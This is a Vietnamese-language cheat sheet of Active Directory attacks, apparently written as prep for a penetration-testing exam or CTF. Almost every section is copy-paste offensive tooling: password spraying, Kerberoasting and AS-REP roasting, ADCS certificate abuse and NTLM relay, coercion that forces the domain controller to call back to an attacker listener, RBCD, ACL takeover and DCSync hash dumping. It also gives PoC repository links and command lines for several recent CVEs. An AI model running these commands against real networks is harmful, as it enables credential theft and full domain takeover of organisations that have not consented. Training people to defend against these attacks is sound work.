# 05. ACTIVE DIRECTORY ATTACKS (2025-2026)

> 1 máy là AD (Domain Controller). Đường vào thường từ:
> - Credential reuse từ Linux/Windows workstation.
> - Domain user (low-priv) -> ADCS / ACL / Kerberos / coercion.
> - Windows workstation đã chiếm -> lấy hash/credential domain.
>
> CVE mới cần nhớ: **BadSuccessor (CVE-2025-53779)**, **Certighost (CVE-2026-54121)**, **LDAP Switcheroo (CVE-2026-70229)**, **NTLM Reflection (CVE-2025-33073)**, **ADCS ESC8/ESC17**.

## 1. Phát hiện DC và enum cơ bản

Ports DC: `53, 88, 135, 139, 389, 445, 464, 636, 3268, 3269, 3389, 5985, 5986, 9389`.

```bash
nmap -Pn -n -p 53,88,135,139,389,445,464,636,3268,3269,3389,5985,5986,9389 -sV <DC>
nxc smb <DC>
nxc smb <DC> -u <USER> -p <PASS>
nxc ldap <DC> -u <USER> -p <PASS> --users --groups --computers --pass-pol --trusted-for-delegation --admin-count
nxc smb <DC> -u <USER> -p <PASS> --shares
```

Nếu chưa có user: thử null/guest, SMB shares, GPP, RID brute, username từ web/PDF/email.

```bash
nxc smb <DC> -u '' -p '' --shares --users
rpcclient -U '' -N <DC> -c 'enumdomusers; enumdomgroups; querydominfo'
impacket-lookupsid <DC>
```

BloodHound:

```bash
bloodhound-python -u <USER> -p <PASS> -d <DOMAIN> -ns <DC> -c All
# hoặc
nxc ldap <DC> -u <USER> -p <PASS> --bloodhound -c All --dns-server <DC>
```

Sau đó mở BloodHound (hoặc phân tích JSON) tìm đường: GenericAll, GenericWrite, WriteOwner, WriteDACL, ForceChangePassword, AddMember, WriteSPN, AllowedToAct, DCSync, CreateChild.

## 2. Kerberos

Đồng bộ giờ trước khi dùng Kerberos:

```bash
sudo ntpdate <DC> 2>/dev/null || sudo rdate -n <DC>
# hoặc chỉnh tay nếu lệch ít
date -u
```

### 2.1 AS-REP Roasting (user không cần pre-auth)

```bash
impacket-GetNPUsers <DOMAIN>/ -dc-ip <DC> -usersfile users.txt -format hashcat -outputfile asrep.txt
nxc ldap <DC> -u users.txt -p '' --asreproast asrep.txt
```

Crack:

```bash
hashcat -m 18200 asrep.txt /usr/share/wordlists/rockyou.txt
john --wordlist=/usr/share/wordlists/rockyou.txt asrep.txt
```

### 2.2 Kerberoasting (user có SPN)

```bash
impacket-GetUserSPNs <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -request -outputfile kerb.txt
nxc ldap <DC> -u <USER> -p <PASS> --kerberoasting kerb.txt
```

Crack:

```bash
hashcat -m 13100 kerb.txt /usr/share/wordlists/rockyou.txt
```

### 2.3 Password spray

```bash
nxc smb <DC> -u users.txt -p 'Password123!' --continue-on-success
nxc ldap <DC> -u users.txt -p 'Password123!' --continue-on-success
nxc winrm <IP> -u users.txt -p 'Password123!' --continue-on-success
```

- Kiểm tra lockout: `nxc ldap <DC> -u <USER> -p <PASS> --pass-pol`.
- Không spray quá ngưỡng; timebox 5 phút.

### 2.4 Dùng ccache / Kerberos auth

```bash
impacket-getTGT <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
export KRB5CCNAME=<USER>.ccache
nxc smb <DC> -u <USER> -p '' -k --use-kcache
impacket-psexec -k -no-pass <DOMAIN>/<USER>@<TARGET>
```

## 3. ADCS (Certificate Services)

### 3.1 Enumerate

```bash
nxc ldap <DC> -u <USER> -p <PASS> -M adcs
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -vulnerable -stdout
certipy-ad find -u <USER>@<DOMAIN> -p <PASS> -dc-ip <DC> -enabled -stdout
```

Chú ý:
- ESC1: template có `Enrollee Supplies Subject` + Client Authentication + enrollment rights.
- ESC8: Web Enrollment `/certsrv/` cho phép NTLM relay (không EPA).
- ESC17 (mới 2026): bypass SAN dù không có `ENROLLEE_SUPPLIES_SUBJECT` (tham khảo SpecterOps).
- Tìm CA name, template, enrollment endpoint.

### 3.2 ESC1 (template cho phép SAN)

```bash
certipy-ad req -u <USER>@<DOMAIN> -p <PASS> \
  -ca <CA_NAME> -template <TEMPLATE> \
  -upn administrator@<DOMAIN> -dc-ip <DC>
# -> administrator.pfx

certipy-ad auth -pfx administrator.pfx -dc-ip <DC>
# -> TGT + NTLM hash của administrator
```

Nếu template yêu cầu `dNSHostName`/`computer` thì thêm `-dns <dc>.<domain>`.

### 3.3 ESC8 (Web Enrollment + NTLM relay)

Điều kiện: CA Web Enrollment `/certsrv/` mở HTTP, không EPA; có account domain; có thể coerce DC/máy khác; CA và victim khác máy.

```bash
# Terminal 1: relay
impacket-ntlmrelayx -t http://<CA>/certsrv/certfnsh.asp --adcs --template DomainController -smb2support

# Terminal 2: coerce DC
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI> METHOD=PetitPotam
# hoặc PetitPotam.py / printerbug.py
```

Nếu listener nằm sau pivot: dùng Ligolo `listener_add --addr 0.0.0.0:445 --to 127.0.0.1:445 --tcp` và đặt LISTENER = IP pivot.

Sau khi có `DC01.pfx`:

```bash
certipy-ad auth -pfx DC01.pfx -dc-ip <DC>
# -> TGT + NT hash của DC01$
impacket-secretsdump -k -no-pass <DOMAIN>/DC01$@<DC> -just-dc
```

### 3.4 ESC17 (2026)

- Lỗi cho phép đặt SAN dù template không bật `ENROLLEE_SUPPLIES_SUBJECT`.
- Dùng `certipy-ad find` bản mới để phát hiện; request như ESC1 với SAN/UPN.
- Tham khảo: SpecterOps / Mustafa Durukan.

### 3.5 Certighost (CVE-2026-54121)

- Lỗi ADCS cross-DC enrollment fallback: CA tin tưởng DC do attacker chỉ định; tạo computer account, dựng rogue SMB/LDAP, lấy cert của DC -> PKINIT -> NT hash/TGT.
- Điều kiện: user domain thấp, có ADCS, CA chưa patch tháng 7/2026.
- PoC: `https://github.com/aniqfakhrul/CVE-2026-54121` (repo `PoC/CVE-2026-54121`).

```bash
sudo python3 certighost.py -d <DOMAIN> -u <USER> -p '<PASS>' --dc-ip <DC>
# -> <DC>.pfx + .ccache
certipy-ad auth -pfx <DC>.pfx -dc-ip <DC>
```

### 3.6 Shadow Credentials

```bash
certipy-ad shadow auto -u <USER>@<DOMAIN> -p <PASS> -account <TARGET> -dc-ip <DC>
certipy-ad auth -pfx <TARGET>.pfx -dc-ip <DC>
```

## 4. ACL / DACL abuse

Dùng BloodHound tìm đường, sau đó:

```bash
# GenericAll / WriteDACL
impacket-dacledit -action write -rights FullControl -principal <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>

# WriteOwner
impacket-owneredit -action write -new-owner <ATTACKER> -target <VICTIM> <DOMAIN>/<USER>:<PASS> -dc-ip <DC>

# ForceChangePassword
impacket-changepasswd <DOMAIN>/<VICTIM>:<NEWPASS>@<DC> -newpass <NEWPASS>

# AddMember
net rpc group addmem "Domain Admins" <USER> -U "<DOMAIN>/<ADMIN>%<PASS>" -S <DC>

# WriteSPN -> targeted Kerberoast
impacket-addspn? / bloodyAD set object ...
```

Công cụ `bloodyAD` (nếu có): `bloodyAD -u user -p pass -d domain --host DC add groupMember ...`.

## 5. RBCD (Resource-Based Constrained Delegation)

```bash
# 1. Tạo computer account (mặc định MachineAccountQuota=10)
impacket-addcomputer <DOMAIN>/<USER>:<PASS> -dc-ip <DC> -computer-name 'EVIL$' -computer-pass 'Pass123!'

# 2. Ghi RBCD lên target
impacket-rbcd -delegate-from 'EVIL$' -delegate-to '<TARGET>$' -action write -dc-ip <DC> <DOMAIN>/<USER>:<PASS>

# 3. Lấy service ticket impersonate administrator
impacket-getST -spn cifs/<TARGET>.<DOMAIN> -impersonate administrator -dc-ip <DC> <DOMAIN>/'EVIL$':'Pass123!'
export KRB5CCNAME=administrator@cifs_<TARGET>.<DOMAIN>@<DOMAIN>.ccache

# 4. Dùng ticket
impacket-psexec -k -no-pass <DOMAIN>/administrator@<TARGET>.<DOMAIN>
```

Lưu ý: kiểm tra `nxc ldap <DC> -u <USER> -p <PASS> -M maq`.

## 6. Delegation

```bash
impacket-findDelegation <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
```

- Unconstrained: `impacket-getST -spn ... -impersonate administrator`.
- Constrained: `impacket-getST -spn <spn> -impersonate administrator <DOMAIN>/<SERVICE>:<PASS>`.
- Protocol transition: S4U2Self + S4U2Proxy.

## 7. BadSuccessor (CVE-2025-53779)

- Windows Server 2025: dMSA (Delegated Managed Service Account).
- User có `CreateChild` trên một OU -> tạo dMSA -> gán `msDS-ManagedAccountPrecededByLink` tới Administrator + `msDS-DelegatedMSAState=2` -> KDC cấp ticket với quyền Administrator.
- Kiểm tra:

```bash
nxc ldap <DC> -u <USER> -p <PASS> -M badsuccessor
```

- Nếu vulnerable, dùng PoC:
  - `https://github.com/0xFuffM3/BadSuccessor-PoC` (repo `PoC/BadSuccessor-PoC`)
  - `SharpSuccessor` / `bloodyAD` / script LDAP.
- Sau khi có ccache của dMSA: dùng `impacket-psexec -k -no-pass` hoặc `certipy` để lấy hash.
- Patch tháng 8/2025; vẫn hữu ích nếu DC chưa patch hoặc có quyền hai phía.

## 8. LDAP Switcheroo (CVE-2026-70229)

- Relay NTLM SMB vào LDAP bind đã ký (bypass LDAP signing) bằng cách nhét payload vào cùng SASL record.
- Điều kiện: coerce được máy victim qua SMB, DC chưa patch tháng 10/2026 (KB5126646).
- PoC: `https://github.com/oOSH4rpZOo/CVE-2026-70229` (repo `PoC/CVE-2026-70229`), wrapper `grayhatkiller/switcheroo`.

```bash
# Terminal 1: listener (RBCD)
sudo python3 CVE-2026-70229.py -t ldap://<DC> -u <USER> -p '<PASS>' -d <DOMAIN> \
  --rbcd --delegate-to '<TARGET>$' --listen-ip <KALI>

# Terminal 2: coerce
printerbug.py '<DOMAIN>/<USER>:<PASS>'@<VICTIM> <KALI>
# hoặc PetitPotam / nxc coerce_plus
```

Sau đó `impacket-getST` / `certipy-ad auth` tùy payload (`--rbcd` hoặc `--shadow`).

## 9. NTLM Reflection (CVE-2025-33073)

- Điều kiện: user domain, tạo được DNS record, target không enforce SMB signing.
- Kiểm tra:

```bash
nxc smb <TARGET> -u <USER> -p <PASS> -M ntlm_reflection
```

- PoC: `https://github.com/mverschu/CVE-2025-33073` (repo `PoC/CVE-2025-33073`).

```bash
python3 CVE-2025-33073.py -u '<DOMAIN>\<USER>' -p '<PASS>' \
  --attacker-ip <KALI> --dns-ip <DC> --dc-fqdn <DC>.<DOMAIN> \
  --target <TARGET>.<DOMAIN> --target-ip <TARGET_IP>
```

- Kết hợp `impacket-ntlmrelayx` để dump SAM / relay.

## 10. Coercion

```bash
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI> METHOD=PetitPotam
nxc smb <DC> -u <USER> -p <PASS> -M coerce_plus -o LISTENER=<KALI>
```

Các kỹ thuật: PetitPotam (EFSRPC), PrinterBug (MS-RPRN), DFSCoerce, ShadowCoerce.

## 11. DCSync / dump domain

```bash
# Có quyền DA hoặc replication rights
impacket-secretsdump <DOMAIN>/<USER>:<PASS>@<DC> -just-dc
nxc smb <DC> -u <USER> -p <PASS> --ntds
mimikatz.exe "lsadump::dcsync /domain:<DOMAIN> /user:administrator"
```

Sau khi có hash `krbtgt`/`Administrator`:

```bash
nxc smb <DC> -u administrator -H <NTHASH> -x whoami
impacket-psexec -hashes :<NTHASH> <DOMAIN>/administrator@<DC>
```

## 12. GPP / LAPS / mật khẩu trong AD

```bash
impacket-Get-GPPPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
nxc smb <DC> -u <USER> -p <PASS> -M gpp_password
nxc ldap <DC> -u <USER> -p <PASS> -M laps
impacket-GetLAPSPassword <DOMAIN>/<USER>:<PASS> -dc-ip <DC>
nxc ldap <DC> -u <USER> -p <PASS> -M get-desc-users
nxc ldap <DC> -u <USER> -p <PASS> -M get-info-users
```

## 13. Flag trên DC / Windows AD

```powershell
Get-ChildItem -Path C:\Users,C:\ -Recurse -Include *local*,*proof*,*flag*,*key* -ErrorAction SilentlyContinue |
  Select-Object FullName,Length
type C:\Users\Administrator\Desktop\proof.txt
type C:\Users\Administrator\Desktop\local.txt
```

Thường 2 flag cuối nằm ở `C:\Users\Administrator\Desktop\` hoặc Desktop của user domain.

## 14. Thứ tự ưu tiên khi vào AD

1. Có domain user -> `nxc smb/ldap`, BloodHound.
2. `certipy-ad find -vulnerable` (ESC1/ESC8/ESC17), `nxc ldap -M adcs`.
3. `nxc ldap -M badsuccessor` (nếu Server 2025).
4. `nxc smb -M ntlm_reflection`; `nxc smb -M coerce_plus`.
5. Kerberoast / AS-REP / password spray.
6. ACL abuse / RBCD / delegation.
7. Certighost / LDAP Switcheroo / ESC8 (nếu có ADCS và chưa patch).
8. DCSync -> DA -> flag.

## 15. Lưu ý

- Luôn đồng bộ giờ trước khi dùng Kerberos.
- Luôn thêm `-dc-ip <DC>` và `--dns-server <DC>` khi qua pivot.
- `certipy-ad` bản mới có thể đổi cú pháp; dùng `-h`.
- Kiểm tra patch/build: `nxc smb <DC>` (OS build), `wmic os get buildnumber` trên DC.
- Nếu ADCS relay bị chặn do reflection: cần CA khác máy với victim (đề có thể bố trí CA riêng).
- Với ESC8 qua Ligolo: nhớ `listener_add` port 445/80 để DC gọi về.
- Không reset mật khẩu DA/Administrator nếu không cần; chỉ đọc flag và ghi bằng chứng.
